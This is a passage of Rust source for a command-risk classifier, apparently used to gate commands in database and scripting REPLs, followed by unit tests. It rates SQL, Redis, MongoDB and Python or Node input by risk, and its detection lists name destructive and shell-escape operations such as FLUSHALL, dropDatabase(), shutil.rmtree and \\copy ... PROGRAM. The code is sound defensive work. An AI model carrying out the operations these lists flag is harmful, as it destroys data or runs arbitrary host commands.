            let tx = matches!(second.as_str(), "" | "TRAN" | "TRANSACTION" | "WORK" | "DEFERRED" | "IMMEDIATE" | "EXCLUSIVE" | "ISOLATION" | "READ");
            if dialect == ReplDialect::Oracle || (!tx && matches!(dialect, ReplDialect::SqlServer | ReplDialect::MySql)) {
                acc = max_risk(acc, warn("Procedural block can run arbitrary statements"));
            }
        }
        "DECLARE" => {
            if dialect != ReplDialect::Postgres {
                acc = max_risk(acc, warn("Procedural block can run arbitrary statements"));
            }
        }
        "START" => {
            if second != "TRANSACTION" {
                acc = max_risk(acc, warn("START runs an external script or changes server state"));
            }
        }
        "PRAGMA" => {
            if toks.iter().any(|t| matches!(t.kind, TokKind::Punct('='))) {
                acc = max_risk(acc, warn("PRAGMA assignment changes database settings"));
            }
        }
        "ATTACH" | "DETACH" => acc = max_risk(acc, warn("Attaches / detaches a database file")),
        "VACUUM" | "REINDEX" | "CLUSTER" | "OPTIMIZE" | "CHECKPOINT" | "REFRESH" | "ANALYZE" => {
            acc = max_risk(acc, warn("Maintenance statement rewrites data or takes locks"));
        }
        "NOTIFY" => acc = max_risk(acc, warn("NOTIFY publishes events to other sessions")),
        "IMPORT" | "EXPORT" | "INSTALL" | "BACKUP" | "RESTORE" => {
            acc = max_risk(acc, warn(format!("{} reads or writes database files", first)));
        }
        "PURGE" | "FLASHBACK" | "AUDIT" | "NOAUDIT" => {
            acc = max_risk(acc, warn(format!("{} changes recoverability or auditing state", first)));
        }
        _ => {}
    }

    if acc.0 == RiskLevel::Safe
        && !SQL_SAFE_FIRST_WORDS.contains(&first.as_str())
        && !matches!(
            first.as_str(),
            "DO" | "INSERT" | "UPDATE" | "DELETE" | "REPLACE" | "MERGE" | "UPSERT" | "DROP" | "TRUNCATE" | "END"
        )
        && !(dialect == ReplDialect::SqlServer && first.starts_with("SP_"))
    {
        return warn(format!("Unrecognized statement `{}` requires operator review", first.to_ascii_lowercase()));
    }
    acc
}

fn classify_backslash(dialect: ReplDialect, s: &str) -> Risk {
    let body = &s[1..];
    if let Some(inner) = body.strip_prefix('!') {
        let client = if dialect == ReplDialect::MySql { "mysql" } else { "psql" };
        return shell_escape_risk(client, inner);
    }
    let cmd: String = body.chars().take_while(|c| !c.is_whitespace()).collect();
    let rest = body[cmd.len()..].trim();
    if dialect == ReplDialect::MySql {
        return match cmd.as_str() {
            "P" if !rest.is_empty() => shell_escape_risk("mysql pager", rest),
            "." => warn("Executes an external SQL script file"),
            _ => safe(),
        };
    }
    let cmd_l = cmd.to_ascii_lowercase();
    match cmd_l.as_str() {
        "g" | "gx" | "o" | "out" | "w" | "write" | "gset" => {
            if let Some(pipe_cmd) = rest.strip_prefix('|') {
                shell_escape_risk("psql", pipe_cmd)
            } else if !rest.is_empty() && cmd_l != "gset" {
                warn("Writes query output to a local file")
            } else {
                safe()
            }
        }
        "gexec" => warn("\\gexec executes every result cell as a new SQL statement"),
        "i" | "ir" | "include" | "include_relative" => warn("Executes an external SQL script file"),
        "copy" => {
            let lower = rest.to_ascii_lowercase();
            if lower.contains("program") {
                crit("\\copy ... PROGRAM executes a local shell command")
            } else if lower.contains(" to stdout") {
                safe()
            } else if lower.contains(" from ") {
                warn("\\copy FROM bulk-loads data into a table")
            } else {
                warn("\\copy TO writes a local file")
            }
        }
        "lo_unlink" | "lo_import" | "lo_export" => warn("Large object operation modifies data"),
        "password" => warn("Changes a database account password"),
        _ => safe(),
    }
}

fn classify_dot_command(dialect: ReplDialect, s: &str) -> Risk {
    let cmd: String = s.chars().take_while(|c| !c.is_whitespace()).collect();
    let rest = s[cmd.len()..].trim();
    let client = if dialect == ReplDialect::DuckDb { "duckdb" } else { "sqlite3" };
    match cmd.to_ascii_lowercase().as_str() {
        ".shell" | ".system" => shell_escape_risk(client, rest),
        ".restore" => crit(".restore overwrites the database contents"),
        ".read" => warn("Executes an external SQL script file"),
        ".import" => warn(".import bulk-loads data into a table"),
        ".load" => warn(".load loads a native extension"),
        ".save" | ".backup" | ".clone" | ".excel" => warn("Writes a database file"),
        _ => safe(),
    }
}

fn assess_sql_risk(dialect: ReplDialect, text: &str) -> Risk {
    let mut acc = safe();
    for stmt in split_sql_statements(dialect, text) {
        acc = max_risk(acc, classify_sql_statement(dialect, &stmt, 0));
        if acc.0 == RiskLevel::Critical {
            break;
        }
    }
    acc
}

// ------------------------------- Redis -------------------------------------------------

const REDIS_SAFE_COMMANDS: &[&str] = &[
    "GET", "MGET", "GETRANGE", "SUBSTR", "STRLEN", "EXISTS", "TYPE", "TTL", "PTTL", "EXPIRETIME",
    "PEXPIRETIME", "HGET", "HMGET", "HGETALL", "HKEYS", "HVALS", "HLEN", "HEXISTS", "HSTRLEN", "HSCAN",
    "HRANDFIELD", "LRANGE", "LLEN", "LINDEX", "LPOS", "SMEMBERS", "SISMEMBER", "SMISMEMBER", "SCARD",
    "SRANDMEMBER", "SSCAN", "SINTER", "SUNION", "SDIFF", "SINTERCARD", "ZRANGE", "ZREVRANGE",
    "ZRANGEBYSCORE", "ZREVRANGEBYSCORE", "ZRANGEBYLEX", "ZREVRANGEBYLEX", "ZCARD", "ZSCORE", "ZMSCORE",
    "ZRANK", "ZREVRANK", "ZCOUNT", "ZLEXCOUNT", "ZSCAN", "ZRANDMEMBER", "ZINTER", "ZUNION", "ZDIFF",
    "XRANGE", "XREVRANGE", "XLEN", "XREAD", "XINFO", "XPENDING", "PFCOUNT", "GEOPOS", "GEODIST",
    "GEOHASH", "GEORADIUS_RO", "GEORADIUSBYMEMBER_RO", "GEOSEARCH", "GETBIT", "BITCOUNT", "BITPOS",
    "SCAN", "RANDOMKEY", "DBSIZE", "INFO", "PING", "ECHO", "TIME", "LASTSAVE", "ROLE", "SELECT", "AUTH",
    "HELLO", "QUIT", "EXIT", "COMMAND", "DUMP", "OBJECT", "PUBSUB", "SUBSCRIBE", "PSUBSCRIBE",
    "SSUBSCRIBE", "UNSUBSCRIBE", "PUNSUBSCRIBE", "MONITOR", "WATCH", "UNWATCH", "MULTI", "DISCARD",
    "READONLY", "READWRITE", "WAIT", "LOLWUT", "SORT_RO", "HELP", "CLEAR", "CONNECT", "TOUCH",
    "LCS", "STRALGO", "JSON.GET", "JSON.MGET", "JSON.TYPE", "FT.SEARCH", "FT.INFO", "TS.GET", "TS.RANGE",
];

const REDIS_WRITE_COMMANDS: &[&str] = &[
    "SET", "SETNX", "SETEX", "PSETEX", "MSET", "MSETNX", "GETSET", "GETDEL", "GETEX", "APPEND", "INCR",
    "INCRBY", "INCRBYFLOAT", "DECR", "DECRBY", "HSET", "HSETNX", "HMSET", "HDEL", "HINCRBY",
    "HINCRBYFLOAT", "LPUSH", "RPUSH", "LPUSHX", "RPUSHX", "LPOP", "RPOP", "LSET", "LREM", "LTRIM",
    "LINSERT", "LMOVE", "BLMOVE", "LMPOP", "BLMPOP", "BLPOP", "BRPOP", "RPOPLPUSH", "BRPOPLPUSH", "SADD",
    "SREM", "SPOP", "SMOVE", "SINTERSTORE", "SUNIONSTORE", "SDIFFSTORE", "ZADD", "ZREM", "ZINCRBY",
    "ZPOPMIN", "ZPOPMAX", "BZPOPMIN", "BZPOPMAX", "ZMPOP", "BZMPOP", "ZREMRANGEBYSCORE",
    "ZREMRANGEBYRANK", "ZREMRANGEBYLEX", "ZUNIONSTORE", "ZINTERSTORE", "ZDIFFSTORE", "ZRANGESTORE",
    "XADD", "XDEL", "XTRIM", "XGROUP", "XACK", "XCLAIM", "XAUTOCLAIM", "XSETID", "XREADGROUP", "PFADD",
    "PFMERGE", "GEOADD", "SETBIT", "SETRANGE", "BITOP", "BITFIELD", "COPY", "MOVE", "RESTORE", "MIGRATE",
    "PUBLISH", "SPUBLISH", "SAVE", "BGSAVE", "BGREWRITEAOF", "SWAPDB", "EXEC", "PERSIST", "SORT",
    "JSON.SET", "JSON.DEL", "TS.ADD",
];

fn assess_redis_line(line: &str) -> Risk {
    let mut words = shell_words(line);
    if words.len() > 1 && words[0].chars().all(|c| c.is_ascii_digit()) {
        words.remove(0);
    }
    let cmd = match words.first() {
        Some(c) => c.to_ascii_uppercase(),
        None => return safe(),
    };
    let sub = words.get(1).map(|s| s.to_ascii_uppercase()).unwrap_or_default();
    match cmd.as_str() {
        "FLUSHALL" | "FLUSHDB" => crit(format!("{} deletes every key", cmd)),
        "SHUTDOWN" => crit("SHUTDOWN stops the Redis server"),
        "DEBUG" => crit("DEBUG can crash or block the Redis server"),
        "SLAVEOF" | "REPLICAOF" => crit("Changes replication topology and may discard the local dataset"),
        "FAILOVER" => crit("FAILOVER switches the primary role"),
        "CONFIG" => match sub.as_str() {
            "SET" | "REWRITE" | "RESETSTAT" => crit(format!("CONFIG {} changes live server configuration", sub)),
            _ => safe(),
        },
        "CLUSTER" => match sub.as_str() {
            "RESET" | "FAILOVER" | "FORGET" | "DELSLOTS" | "DELSLOTSRANGE" | "FLUSHSLOTS" => {
                crit(format!("CLUSTER {} changes cluster topology", sub))
            }
            "ADDSLOTS" | "ADDSLOTSRANGE" | "MEET" | "REPLICATE" | "SETSLOT" | "SAVECONFIG" | "BUMPEPOCH" => {
                warn(format!("CLUSTER {} modifies cluster state", sub))
            }
            _ => safe(),
        },
        "MODULE" => match sub.as_str() {
            "LOAD" | "LOADEX" | "UNLOAD" => crit("MODULE LOAD/UNLOAD runs native code inside the server"),
            _ => safe(),
        },
        "DEL" | "UNLINK" => warn(format!("{} deletes keys", cmd)),
        "EXPIRE" | "PEXPIRE" | "EXPIREAT" | "PEXPIREAT" => warn("Sets key expiration (keys will be deleted)"),
        "RENAME" | "RENAMENX" => warn("Renames keys"),
        "EVAL" | "EVALSHA" | "EVAL_RO" | "EVALSHA_RO" | "FCALL" | "FCALL_RO" | "SCRIPT" | "FUNCTION" => {
            warn("Lua scripts / functions can run arbitrary commands")
        }
        "KEYS" => warn("KEYS blocks the server while scanning the whole keyspace"),
        "CLIENT" => match sub.as_str() {
            "KILL" | "PAUSE" | "UNPAUSE" | "NO-EVICT" | "NO-TOUCH" | "REPLY" | "UNBLOCK" => {
                warn(format!("CLIENT {} affects other client connections", sub))
            }
            _ => safe(),
        },
        "ACL" => match sub.as_str() {
            "SETUSER" | "DELUSER" | "LOAD" | "SAVE" | "DRYRUN" => warn("Modifies ACL users / permissions"),
            _ => safe(),
        },
        "MEMORY" if sub == "PURGE" => warn("MEMORY PURGE releases allocator memory"),
        "LATENCY" if sub == "RESET" => warn("Resets latency statistics"),
        "SLOWLOG" if sub == "RESET" => warn("Clears the slow log"),
        "MEMORY" | "LATENCY" | "SLOWLOG" => safe(),
        c if REDIS_WRITE_COMMANDS.contains(&c) => {
            if c == "SORT" && !words.iter().any(|w| w.eq_ignore_ascii_case("STORE")) {
                safe()
            } else {
                warn(format!("{} writes data", c))
            }
        }
        c if REDIS_SAFE_COMMANDS.contains(&c) => safe(),
        _ => warn(format!("Unrecognized Redis command `{}` requires operator review", cmd.to_ascii_lowercase())),
    }
}

fn assess_redis_risk(text: &str) -> Risk {
    let mut acc = safe();
    for line in text.lines() {
        let t = line.trim();
        if t.is_empty() {
            continue;
        }
        acc = max_risk(acc, assess_redis_line(t));
    }
    acc
}

// ------------------------------- MongoDB -----------------------------------------------

fn assess_mongo_risk(text: &str) -> Risk {
    let compact: String = text.chars().filter(|c| !c.is_whitespace()).collect::<String>().to_lowercase();
    let has = |p: &str| compact.contains(p);

    if has(".dropdatabase(") || has("dropdatabase:") {
        return crit("dropDatabase() permanently destroys the whole database");
    }
    if has(".drop(") {
        return crit("drop() permanently destroys the collection");
    }
    if has("deletemany({})") || has("deletemany({},") || has("deletemany()") {
        return crit("deleteMany with an empty filter removes every document");
    }
    if has(".remove({})") || has(".remove({},") || has(".remove()") {
        return crit("remove({}) removes every document");
    }
    if has("updatemany({},") {
        return crit("updateMany with an empty filter rewrites every document");
    }
    if has("shutdownserver(") || has("{shutdown:") {
        return crit("Shuts down the MongoDB server");
    }
    if has("dropuser(") || has("dropallusers(") || has("dropallroles(") || has("dropuser:") {
        return crit("Drops database users / roles");
    }

    let mut acc = safe();
    let warn_patterns: &[(&str, &str)] = &[
        (".insert(", "Inserts documents"),
        (".insertone(", "Inserts documents"),
        (".insertmany(", "Inserts documents"),
        (".update(", "Updates documents"),
        (".updateone(", "Updates documents"),
        (".updatemany(", "Updates documents"),
        (".replaceone(", "Replaces a document"),
        (".deleteone(", "Deletes documents"),
        (".deletemany(", "Deletes documents"),
        (".remove(", "Deletes documents"),
        (".findoneandupdate(", "Updates a document"),
        (".findoneanddelete(", "Deletes a document"),
        (".findoneandreplace(", "Replaces a document"),
        (".findandmodify(", "Modifies a document"),
        (".bulkwrite(", "Bulk write modifies documents"),
        (".createindex(", "Index build can lock and load the server"),
        (".createindexes(", "Index build can lock and load the server"),
        (".ensureindex(", "Index build can lock and load the server"),
        (".dropindex(", "Drops an index"),
        (".dropindexes(", "Drops indexes"),
        (".renamecollection(", "Renames a collection"),
        (".createcollection(", "Creates a collection"),
        (".createuser(", "Creates a database user"),
        (".updateuser(", "Changes a database user"),
        (".grantrolestouser(", "Changes user privileges"),
        (".revokerolesfromuser(", "Changes user privileges"),
        (".runcommand(", "runCommand can execute any server command"),
        (".admincommand(", "adminCommand can execute any server command"),
        ("$out", "Aggregation $out overwrites a collection"),
        ("$merge", "Aggregation $merge writes into a collection"),
        (".killop(", "Kills a running operation"),
        ("rs.stepdown(", "Steps down the replica set primary"),
        ("rs.reconfig(", "Reconfigures the replica set"),
        ("rs.remove(", "Removes a replica set member"),
        ("rs.add(", "Adds a replica set member"),
        (".mapreduce(", "mapReduce may write output collections"),
        (".setprofilinglevel(", "Changes the profiler level"),
        (".fsynclock(", "fsyncLock blocks all writes"),
        ("sh.", "Changes sharding configuration"),
        (".eval(", "Executes server-side JavaScript"),
    ];
    for (pat, reason) in warn_patterns {
        if has(pat) {
            // `sh.status()` is read-only
            if *pat == "sh." && !compact.contains("sh.") {
                continue;
            }
            if *pat == "sh." {
                let only_status = compact
                    .match_indices("sh.")
                    .all(|(p, _)| compact[p..].starts_with("sh.status(") || compact[p..].starts_with("sh.help("));
                let is_word_start = compact
                    .match_indices("sh.")
                    .any(|(p, _)| p == 0 || !compact[..p].ends_with(|c: char| c.is_alphanumeric() || c == '_' || c == '.'));
                if only_status || !is_word_start {
                    continue;
                }
            }
            acc = max_risk(acc, warn(*reason));
            break;
        }
    }
    // mongosh embeds Node.js: also check script-level side effects (fs / child_process)
    let script = assess_script_risk(text);
    max_risk(acc, script)
}

// ------------------------------- Python / Node -----------------------------------------

/// Extracts string literal contents from source text (single, double and backtick quotes).
fn string_literals(text: &str) -> Vec<String> {
    let chars: Vec<char> = text.chars().collect();
    let mut out = Vec::new();
    let mut i = 0;
    while i < chars.len() {
        let c = chars[i];
        if c == '\'' || c == '"' || c == '`' {
            let mut j = i + 1;
            let mut lit = String::new();
            while j < chars.len() && chars[j] != c {
                if chars[j] == '\\' && j + 1 < chars.len() {
                    lit.push(chars[j + 1]);
                    j += 2;
                    continue;
                }
                lit.push(chars[j]);
                j += 1;
            }
            out.push(lit);
            i = j + 1;
        } else {
            i += 1;
        }
    }
    out
}

/// True if a Python `open(...)` call in `lower` uses a write / append / create mode.
fn python_open_writes(lower: &str) -> bool {
    let mut from = 0;
    while let Some(rel) = lower[from..].find("open(") {
        let start = from + rel;
        let is_call = start == 0
            || !lower[..start].ends_with(|c: char| c.is_alphanumeric() || c == '_')
            || lower[..start].ends_with("io.open")
            || lower[..start].ends_with("codecs.");
        let args_start = start + "open(".len();
        // Collect arguments until the matching close paren
        let mut depth = 1;
        let mut end = args_start;
        let bytes: Vec<char> = lower[args_start..].chars().collect();
        let mut consumed = 0usize;
        let mut quote: Option<char> = None;
        for ch in &bytes {
            consumed += ch.len_utf8();
            match quote {
                Some(q) => {
                    if *ch == q {
                        quote = None;
                    }
                }
                None => match ch {
                    '\'' | '"' => quote = Some(*ch),
                    '(' => depth += 1,
                    ')' => {
                        depth -= 1;
                        if depth == 0 {
                            break;
                        }
                    }
                    _ => {}
                },
            }
            end = args_start + consumed;
        }
        if is_call {
            let args = &lower[args_start..end.min(lower.len())];
            let parts: Vec<&str> = split_top_level_commas(args);
            for (idx, part) in parts.iter().enumerate() {
                let p = part.trim();
                let mode_val = if let Some(v) = p.strip_prefix("mode=") {
                    Some(v.trim())
                } else if idx == 1 {
                    Some(p)
                } else {
                    None
                };
                if let Some(m) = mode_val {
                    let m = m.trim_matches(|c| c == '\'' || c == '"');
                    if m.contains('w') || m.contains('a') || m.contains('x') || m.contains('+') {
                        return true;
                    }
                }
            }
        }
        from = args_start;
    }
    false
}

fn split_top_level_commas(s: &str) -> Vec<&str> {
    let mut parts = Vec::new();
    let mut depth = 0i32;
    let mut quote: Option<char> = None;
    let mut last = 0;
    for (idx, ch) in s.char_indices() {
        match quote {
            Some(q) => {
                if ch == q {
                    quote = None;
                }
            }
            None => match ch {
                '\'' | '"' => quote = Some(ch),
                '(' | '[' | '{' => depth += 1,
                ')' | ']' | '}' => depth -= 1,
                ',' if depth == 0 => {
                    parts.push(&s[last..idx]);
                    last = idx + 1;
                }
                _ => {}
            },
        }
    }
    parts.push(&s[last..]);
    parts
}

fn assess_script_risk(text: &str) -> Risk {
    let lower = text.to_lowercase();
    let compact: String = lower.chars().filter(|c| !c.is_whitespace()).collect();

    // Critical: recursive deletions
    if compact.contains("shutil.rmtree(") {
        return crit("shutil.rmtree recursively deletes a directory tree");
    }
    if compact.contains("os.removedirs(") {
        return crit("os.removedirs recursively deletes directories");
    }
    let recursive = compact.contains("recursive:true") || compact.contains("recursive=true");
    if recursive
        && (compact.contains("rmsync(")
            || compact.contains("rmdirsync(")
            || compact.contains("fs.rm(")
            || compact.contains("fs.rmdir(")
            || compact.contains("promises.rm(")
            || compact.contains("deno.remove("))
    {
        return crit("Recursive filesystem deletion");
    }

    // Shell execution: evaluate the embedded command with the shell risk engine
    let exec_markers = [
        "os.system(", "os.popen(", "subprocess.", "child_process", "execsync(", "spawnsync(",
        "execfilesync(", "deno.run(", "deno.command(", "bun.spawn(", "pty.spawn(", "os.exec", "os.spawn",
        "commands.getoutput(",
    ];
    if let Some(marker) = exec_markers.iter().find(|m| compact.contains(*m)) {
        let literals = string_literals(text);
        let joined = literals.join(" ");
        let mut acc = warn(format!("`{}` executes host commands", marker.trim_end_matches('(')));
        if !joined.trim().is_empty() {
            let (lvl, reason) = AiEngine::assess_risk(&joined);
            if lvl == RiskLevel::Critical {
                acc = (
                    RiskLevel::Critical,
                    Some(format!(
                        "Embedded host command is critical{}",
                        reason.map(|r| format!(": {}", r)).unwrap_or_default()
                    )),
                );
            }
        }
        return acc;
    }

    let warn_patterns: &[(&str, &str)] = &[
        ("os.remove(", "Deletes a file"),
        ("os.unlink(", "Deletes a file"),
        ("os.rmdir(", "Deletes a directory"),
        ("os.rename(", "Renames a file"),
        ("os.replace(", "Replaces a file"),
        ("os.kill(", "Sends a signal to a process"),
        ("os.chmod(", "Changes file permissions"),
        ("os.chown(", "Changes file ownership"),
        ("shutil.move(", "Moves files"),
        ("shutil.copy", "Copies / overwrites files"),
        (".write_text(", "Writes a file"),
        (".write_bytes(", "Writes a file"),
        (".unlink(", "Deletes a file"),
        (".rmdir(", "Deletes a directory"),
        ("fs.writefile", "Writes a file"),
        ("fs.appendfile", "Appends to a file"),
        ("fs.unlink", "Deletes a file"),
        ("fs.rm(", "Deletes files"),
        ("fs.rmsync(", "Deletes files"),
        ("fs.rmdir", "Deletes a directory"),
        ("fs.rename", "Renames a file"),
        ("fs.truncate", "Truncates a file"),
        ("fs.copyfile", "Copies / overwrites files"),
        ("fs.createwritestream(", "Writes a file"),
        ("fs.chmod", "Changes file permissions"),
        ("process.kill(", "Sends a signal to a process"),
        ("deno.remove(", "Deletes files"),
        ("deno.writetextfile(", "Writes a file"),
        ("deno.writefile(", "Writes a file"),
        ("bun.write(", "Writes a file"),
    ];
    for (pat, reason) in warn_patterns {
        if compact.contains(pat) {
            return warn(*reason);
        }
    }
    if python_open_writes(&lower) {
        return warn("open() in write / append mode modifies a file");
    }
    safe()
}

// =====================================================================================
// Tests
// =====================================================================================

#[cfg(test)]
mod tests {
    use super::*;

    fn lvl(d: ReplDialect, s: &str) -> RiskLevel {
        assess_statement_risk(d, s).0
    }

    // ---------------- Dialect basics ----------------

    #[test]
    fn test_dialect_as_str_round_trip() {
        for d in ReplDialect::ALL {
            assert_eq!(ReplDialect::from_str(d.as_str()), Some(d));
        }
        assert_eq!(ReplDialect::from_str("dialect:PostgreSQL"), Some(ReplDialect::Postgres));
        assert_eq!(ReplDialect::from_str("shell"), None);
        assert!(ReplDialect::Oracle.is_sql());
        assert!(!ReplDialect::Redis.is_sql());
        assert!(!ReplDialect::Generic.is_repl());
    }

    // ---------------- Launcher inference ----------------

    #[test]
    fn test_infer_from_launcher_binaries() {
        let cases = [
            ("mysql -uroot -p", ReplDialect::MySql),
            ("mariadb -h db", ReplDialect::MySql),
            ("obclient -h127.0.0.1 -P2881", ReplDialect::MySql),
            ("/usr/bin/psql -U postgres", ReplDialect::Postgres),
            ("gsql -d postgres", ReplDialect::Postgres),
            ("sqlplus / as sysdba", ReplDialect::Oracle),
            ("disql SYSDBA/SYSDBA@localhost:5236", ReplDialect::Oracle),
            ("rman target /", ReplDialect::Oracle),
            ("sqlcmd -S localhost -U sa", ReplDialect::SqlServer),
            ("sqlite3 test.db", ReplDialect::Sqlite),
            ("clickhouse-client --host ch", ReplDialect::ClickHouse),
            ("clickhouse client", ReplDialect::ClickHouse),
            ("duckdb", ReplDialect::DuckDb),
            ("redis-cli -h 10.0.0.1 -p 6379", ReplDialect::Redis),
            ("valkey-cli", ReplDialect::Redis),
            ("mongosh mongodb://localhost", ReplDialect::Mongo),
            ("mongo", ReplDialect::Mongo),
            ("python3", ReplDialect::Python),
            ("python3.11", ReplDialect::Python),
            ("ipython", ReplDialect::Python),
            ("node", ReplDialect::Node),
            ("deno", ReplDialect::Node),
            ("ts-node", ReplDialect::Node),
            ("\"C:\\Program Files\\MySQL\\bin\\mysql.exe\" -u root", ReplDialect::MySql),
            ("C:\\mysql\\bin\\mysql.exe -u root", ReplDialect::MySql),
        ];
        for (cmd, want) in cases {
            assert_eq!(infer_dialect(cmd, "", ""), want, "launcher: {}", cmd);
        }
    }

    #[test]
    fn test_infer_through_wrappers() {
        let cases = [
            ("sudo -u postgres psql", ReplDialect::Postgres),
            ("sudo -i mysql", ReplDialect::MySql),
            ("env PGPASSWORD=x psql -h db", ReplDialect::Postgres),
            ("MYSQL_PWD=x mysql -uroot", ReplDialect::MySql),
            ("docker exec -it mysql8 mysql -uroot -p", ReplDialect::MySql),
            ("docker exec -it -u postgres pg psql", ReplDialect::Postgres),
            ("podman exec -ti redis redis-cli", ReplDialect::Redis),
            ("docker compose exec db psql -U app", ReplDialect::Postgres),
            ("docker run -it --rm --network host mongo:7 mongosh", ReplDialect::Mongo),
            ("docker run -it --entrypoint redis-cli redis:7", ReplDialect::Redis),
            ("kubectl exec -it pod/mysql-0 -n db -- mysql -uroot -p", ReplDialect::MySql),
            ("kubectl exec -it redis-0 redis-cli", ReplDialect::Redis),
            ("kubectl -n prod exec -it pg-0 -c postgres -- psql", ReplDialect::Postgres),
            ("docker exec -it app sh -c \"python3\"", ReplDialect::Python),
            ("cd /srv && sqlite3 app.db", ReplDialect::Sqlite),
        ];
        for (cmd, want) in cases {
            assert_eq!(infer_dialect(cmd, "", ""), want, "wrapper: {}", cmd);
        }
        assert_eq!(infer_dialect("docker exec -it web bash", "", ""), ReplDialect::Generic);
        assert_eq!(infer_dialect("ssh root@10.0.0.2", "", ""), ReplDialect::Generic);
    }

    // ---------------- Prompt inference ----------------

    #[test]
    fn test_infer_from_prompt_shapes() {
        let cases = [
            ("mysql> ", ReplDialect::MySql),
            ("MariaDB [shop]> ", ReplDialect::MySql),
            ("postgres=# ", ReplDialect::Postgres),
            ("app_db=> ", ReplDialect::Postgres),
            ("app_db-# ", ReplDialect::Postgres),
            ("postgres=*# ", ReplDialect::Postgres),
            ("SQL> ", ReplDialect::Oracle),
            ("1> ", ReplDialect::SqlServer),
            ("sqlite> ", ReplDialect::Sqlite),
            ("ch-node-1 :) ", ReplDialect::ClickHouse),
            ("D ", ReplDialect::DuckDb),
            ("127.0.0.1:6379> ", ReplDialect::Redis),
            ("127.0.0.1:6379[2]> ", ReplDialect::Redis),
            ("test> ", ReplDialect::Mongo),
            ("rs0:PRIMARY> ", ReplDialect::Mongo),
            ("rs0 [direct: primary] shop> ", ReplDialect::Mongo),
            (">>> ", ReplDialect::Python),
            ("In [3]: ", ReplDialect::Python),
            ("> ", ReplDialect::Node),
        ];
        for (prompt, want) in cases {
            assert_eq!(infer_dialect("ssh db01", prompt, ""), want, "prompt: {:?}", prompt);
        }
        // Shell / device prompts must not be misdetected
        for p in ["root@host:~# ", "user@box:/srv$ ", "PS C:\\Users\\me> ", "Switch> ", "<H3C>", "C:\\Users\\x>"] {
            assert_eq!(infer_dialect("ssh h", p, ""), ReplDialect::Generic, "prompt: {:?}", p);
        }
        // mysql continuation prompt alone is ambiguous
        assert_eq!(dialect_from_prompt("    -> "), None);
    }

    #[test]
    fn test_infer_from_banner() {
        assert_eq!(
            infer_dialect("ssh db", "", "Welcome to the MySQL monitor.  Commands end with ; or \\g.\nServer version: 8.0.36 MySQL Community Server"),
            ReplDialect::MySql
        );
        assert_eq!(infer_dialect("", "", "psql (15.4)\nType \"help\" for help."), ReplDialect::Postgres);
        assert_eq!(infer_dialect("", "", "SQL*Plus: Release 19.0.0.0.0 - Production"), ReplDialect::Oracle);
        assert_eq!(infer_dialect("", "", "ClickHouse client version 24.3.1.\nConnected to ClickHouse server version 24.3.1."), ReplDialect::ClickHouse);
        assert_eq!(infer_dialect("", "", "Current Mongosh Log ID: x\nUsing MongoDB: 7.0.5"), ReplDialect::Mongo);
        assert_eq!(infer_dialect("", "", "Python 3.11.4 (main, Jun  7 2023)"), ReplDialect::Python);
        assert_eq!(infer_dialect("", "", "Welcome to Node.js v20.11.0.\nType \".help\" for more information."), ReplDialect::Node);
        // MySQL banner mentions Oracle Corporation but is still MySQL
        assert_eq!(
            infer_dialect("", "", "Server version: 8.0.36\nCopyright (c) 2000, 2024, Oracle and/or its affiliates."),
            ReplDialect::MySql
        );
        // Bare `name>` prompt + MongoDB banner
        assert_eq!(infer_dialect("", "shop> ", "Using MongoDB: 7.0.5"), ReplDialect::Mongo);
        // Shell prompt wins over a stale banner
        assert_eq!(infer_dialect("", "root@h:~# ", "PostgreSQL"), ReplDialect::Generic);
    }

    // ---------------- Banner versions ----------------

    #[test]
    fn test_extract_banner_version() {
        let cases = [
            ("Server version: 8.0.36 MySQL Community Server - GPL", "MySQL 8.0.36"),
            ("Server version: 10.11.6-MariaDB-1:10.11.6+maria~ubu2204 mariadb.org binary distribution", "MariaDB 10.11.6"),
            ("Server version: 5.5.5-10.11.6-MariaDB", "MariaDB 10.11.6"),
            ("psql (15.4)\nType \"help\" for help.", "psql 15.4"),
            ("psql (16.1, server 14.2)", "psql 16.1"),
            ("SQL*Plus: Release 19.0.0.0.0 - Production on Mon", "SQL*Plus 19.0.0.0.0"),
            ("Python 3.11.4 (main, Jun  7 2023, 00:00:00) [GCC 12.2.0] on linux", "Python 3.11.4"),
            ("Welcome to Node.js v20.11.0.\nType \".help\" for more information.", "Node.js v20.11.0"),
            ("redis-cli 7.2.4", "redis-cli 7.2.4"),
            ("ClickHouse server version 24.3", "ClickHouse 24.3"),
            ("ClickHouse client version 24.3.1.2672 (official build).", "ClickHouse 24.3.1.2672"),
            ("SQLite version 3.45.1 2024-01-30 16:01:20", "SQLite 3.45.1"),
            ("Using MongoDB:\t\t7.0.5\nUsing Mongosh:\t\t2.1.1", "MongoDB 7.0.5"),
        ];
        for (banner, want) in cases {
            assert_eq!(extract_banner_version(banner).as_deref(), Some(want), "banner: {}", banner);
        }
        assert_eq!(extract_banner_version("hello world"), None);
    }

    // ---------------- Error detection ----------------

    #[test]
    fn test_detect_statement_error() {
        use ReplDialect::*;
        let cases: &[(ReplDialect, &str, Option<&str>)] = &[
            (MySql, "ERROR 1064 (42000): You have an error in your SQL syntax", Some("ERROR 1064 (42000): You have an error in your SQL syntax")),
            (MySql, "+---+\n| 1 |\n+---+\n1 row in set (0.00 sec)", None),
            (Postgres, "ERROR:  relation \"x\" does not exist\nLINE 1: select * from x;", Some("ERROR:  relation \"x\" does not exist")),
            (Oracle, "select * from x\n              *\nERROR at line 1:\nORA-00942: table or view does not exist", Some("ORA-00942: table or view does not exist")),
            (Oracle, "SP2-0042: unknown command \"foo\" - rest of line ignored.", Some("SP2-0042: unknown command \"foo\" - rest of line ignored.")),
            (SqlServer, "Msg 208, Level 16, State 1, Server x, Line 1\nInvalid object name 'x'.", Some("Msg 208, Level 16, State 1, Server x, Line 1")),
            (Sqlite, "Parse error: no such table: x", Some("Parse error: no such table: x")),
            (Sqlite, "Error: no such table: x", Some("Error: no such table: x")),
            (Sqlite, "Runtime error: near line 1", Some("Runtime error: near line 1")),
            (ClickHouse, "Received exception from server (version 24.3.1):\nCode: 60. DB::Exception: Table default.x does not exist.", Some("Received exception from server (version 24.3.1):")),
            (ClickHouse, "Code: 62. DB::Exception: Syntax error", Some("Code: 62. DB::Exception: Syntax error")),
            (DuckDb, "Catalog Error: Table with name x does not exist!", Some("Catalog Error: Table with name x does not exist!")),
            (Redis, "(error) ERR unknown command 'FOO'", Some("(error) ERR unknown command 'FOO'")),
            (Redis, "(integer) 1", None),
            (Mongo, "MongoServerError: not authorized on admin", Some("MongoServerError: not authorized on admin")),
            (Mongo, "Uncaught:\nSyntaxError: Unexpected token", Some("SyntaxError: Unexpected token")),
